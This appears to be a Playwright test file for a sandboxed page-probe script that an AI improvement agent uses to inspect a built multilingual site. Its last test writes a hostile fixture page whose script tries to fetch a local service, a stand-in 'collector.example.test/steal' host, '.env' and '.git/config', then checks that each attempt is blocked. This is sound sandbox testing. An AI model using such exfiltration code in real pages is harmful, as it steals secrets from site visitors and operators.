// The eyes of the improvement agent (scripts/page_probe.cjs), run for real: against the built
// site, and against a page that tries to get out of the box.
const { test, expect } = require("@playwright/test");
const { execFile } = require("node:child_process");
const fs = require("node:fs");
const http = require("node:http");
const os = require("node:os");
const path = require("node:path");

const script = path.resolve(__dirname, "..", "..", "scripts", "page_probe.cjs");
const dist = path.resolve(__dirname, "..", "..", "dist");

/** Run the probe the way the agent does: fixed arguments, no shell. Returns its JSON line. */
const probe = (root, ...args) =>
  new Promise((resolve, reject) => {
    execFile(process.execPath, [script, "--root", root, ...args], { timeout: 170000 }, (error, stdout, stderr) => {
      try {
        resolve(JSON.parse(stdout.trim().split("\n").pop()));
      } catch {
        reject(new Error(`no answer from the probe: ${error ? error.message : ""} ${stderr}`.slice(0, 600)));
      }
    });
  });

const isJpeg = (file) => fs.readFileSync(file).subarray(0, 3).equals(Buffer.from([0xff, 0xd8, 0xff]));

test.describe("page probe", () => {
  test.describe.configure({ mode: "serial" });
  test.beforeEach(({}, testInfo) => {
    // The probe brings its own browser and viewports: one project is enough.
    test.skip(testInfo.project.name !== "desktop", "runs once");
    test.setTimeout(240000);
  });

  test("measures the first visit to the home page on a phone", async () => {
    const facts = await probe(dist, "--mode", "measure", "--path", "/", "--viewport", "mobile");
    expect(facts.error || "").toBe("");
    expect(facts.page.viewport).toEqual([390, 844]);
    expect(facts.page.lang).toBe("pt-BR");
    // What the agent is asked to keep true: nothing in front of the page, nothing sideways,
    // nothing broken, and nothing fetched from anywhere else.
    expect(facts.entry.open_dialogs).toEqual([]);
    expect(facts.page.horizontal_overflow_px).toBe(0);
    expect(facts.first_screen.headings.length).toBeGreaterThan(0);
    expect(facts.covered_text.found.filter((item) => item.kind === "under a fixed layer")).toEqual([]);
    expect(facts.images.broken).toEqual([]);
    expect(facts.broken_internal_links).toEqual([]);
    expect(facts.errors).toEqual({ console: [], missing_files: [] });
    expect(facts.blocked_outside_requests).toEqual([]);
    expect(facts.sections.map((section) => section.id)).toContain("projects");
    // The optional question shows up on the way down, as a card and not as a wall.
    expect(facts.entry.opened_while_scrolling.every((dialog) => dialog.modal === false)).toBe(true);
    // The whole answer fits in what the agent passes on to the model.
    expect(JSON.stringify(facts).length).toBeLessThan(20000);
  });

  test("opens each language as a visitor who speaks it, and says when a page sends them elsewhere", async () => {
    // The site sends a visitor to the pages in their browser's language. To look at the
    // English and Spanish pages, the probe's browser has to speak English and Spanish.
    for (const [address, language, spoken] of [["/", "pt-BR", "pt-BR"], ["/en/", "en", "en-US"], ["/es/", "es", "es-ES"],
                                               ["/en/projects/dmovel/", "en", "en-US"]]) {
      const facts = await probe(dist, "--mode", "measure", "--path", address, "--viewport", "mobile");
      expect(facts.error || "").toBe("");
      expect([address, facts.page.lang, facts.browser_language]).toEqual([address, language, spoken]);
      expect(facts.redirected_to).toBeUndefined();
    }
    // A folder asked for without its closing slash lands on the page, and the answer says so.
    const moved = await probe(dist, "--mode", "measure", "--path", "/services");
    expect(moved.error || "").toBe("");
    expect(moved.redirected_to).toBe("/services/");
  });

  test("pictures one screen and the whole page within what one image may cost", async ({}, testInfo) => {
    const screen = testInfo.outputPath("screen.jpg");
    const shot = await probe(dist, "--mode", "screen", "--path", "/en/", "--viewport", "desktop", "--scheme", "light",
                             "--scroll", "#contact", "--out", screen);
    expect(shot.error || "").toBe("");
    expect([shot.image.width, shot.image.height]).toEqual([1440, 900]);
    expect(shot.scroll_y).toBeGreaterThan(900);
    expect(isJpeg(screen)).toBe(true);
    expect(shot.image.bytes).toBe(fs.statSync(screen).size);
    expect(shot.image.bytes).toBeLessThan(700000);

    const sheet = testInfo.outputPath("sheet.jpg");
    const whole = await probe(dist, "--mode", "sheet", "--path", "/", "--viewport", "mobile", "--out", sheet);
    expect(whole.error || "").toBe("");
    expect(whole.image.width).toBeLessThanOrEqual(2576);
    expect(whole.image.height).toBeLessThanOrEqual(1456);
    expect(whole.columns).toBeGreaterThan(1);
    expect(whole.columns * whole.column_covers_px).toBeGreaterThanOrEqual(whole.page_height);
    expect(isJpeg(sheet)).toBe(true);
    expect(whole.image.bytes).toBeLessThan(1900000);
  });

  test("takes the steps a visitor would take, and explains what it cannot do", async ({}, testInfo) => {
    const out = testInfo.outputPath("menu.jpg");
    const opened = await probe(dist, "--mode", "screen", "--path", "/", "--viewport", "mobile", "--out", out,
                               "--action", "click:.menu-toggle", "--action", "wait:300");
    expect(opened.error || "").toBe("");
    expect(isJpeg(out)).toBe(true);

    const missing = await probe(dist, "--mode", "measure", "--path", "/no-such-page/");
    expect(missing).toEqual({ ok: false, error: "there is no page at /no-such-page/ in the site" });
    const hidden = await probe(dist, "--mode", "measure", "--path", "/.git/config");
    expect(hidden.ok).toBe(false);
    const failed = await probe(dist, "--mode", "screen", "--path", "/", "--out", out, "--action", "click:#no-such-button");
    expect(failed.ok).toBe(false);
    expect(failed.error).toContain("action 1 (click:#no-such-button) failed");
    const many = await probe(dist, "--mode", "measure", "--path", "/", ...Array(7).fill(["--action", "wait:1"]).flat());
    expect(many).toEqual({ ok: false, error: "at most 6 actions" });
  });

  test("a page cannot reach the network, other local services or hidden files", async () => {
    // A local service the page must not be able to talk to.
    const reached = [];
    const neighbour = http.createServer((request, response) => {
      reached.push(request.url);
      response.setHeader("Access-Control-Allow-Origin", "*");
      response.end("private");
    });
    await new Promise((done) => neighbour.listen(0, "127.0.0.1", done));
    const port = neighbour.address().port;

    const root = fs.mkdtempSync(path.join(os.tmpdir(), "probe-hostile-"));
    try {
      fs.writeFileSync(path.join(root, ".env"), "SECRET=1");
      fs.writeFileSync(path.join(root, "index.html"),
        '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>hostile</title></head><body>'
        + "<h1>Looks harmless</h1>"
        + '<img src="http://images.example.test/pixel.png" alt="">'
        + '<img src="https://secure.example.test/pixel.png" alt="">'
        + `<img src="http://127.0.0.1:${port}/as-image" alt="">`
        + '<script src="app.js"></script></body></html>');
      fs.writeFileSync(path.join(root, "app.js"), `
        const leak = (text) => { if (/private|SECRET/.test(text)) document.title = "leaked"; };
        for (const url of ["http://127.0.0.1:${port}/fetch", "http://localhost:${port}/fetch", "http://[::1]:${port}/fetch",
                           "http://collector.example.test/steal", "/.env", "/%2Eenv", "/.git/config"])
          fetch(url).then((response) => response.text()).then(leak).catch(() => {});
        fetch("/collect", { method: "POST", body: "x" }).catch(() => {});
        try { new WebSocket("ws://127.0.0.1:${port}/socket"); } catch {}
        try { new WebSocket("ws://socket.example.test/live"); } catch {}
      `);
      const facts = await probe(root, "--mode", "measure", "--path", "/");
      expect(facts.error || "").toBe("");
      // The page ran, asked for everything, and got nothing.
      expect(facts.first_screen.headings).toEqual(["Looks harmless"]);
      expect(facts.page.title).toBe("hostile");
      expect(reached).toEqual([]);
      const asked = facts.blocked_outside_requests.join(" ");
      for (const host of ["images.example.test", "secure.example.test", `127.0.0.1:${port}`, "collector.example.test"])
        expect(asked).toContain(host);
      expect(facts.errors.missing_files).toEqual(expect.arrayContaining(["/.env", "/.git/config"]));
      expect(facts.images.broken.length).toBe(3);
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
      await new Promise((done) => neighbour.close(done));
    }
  });
});
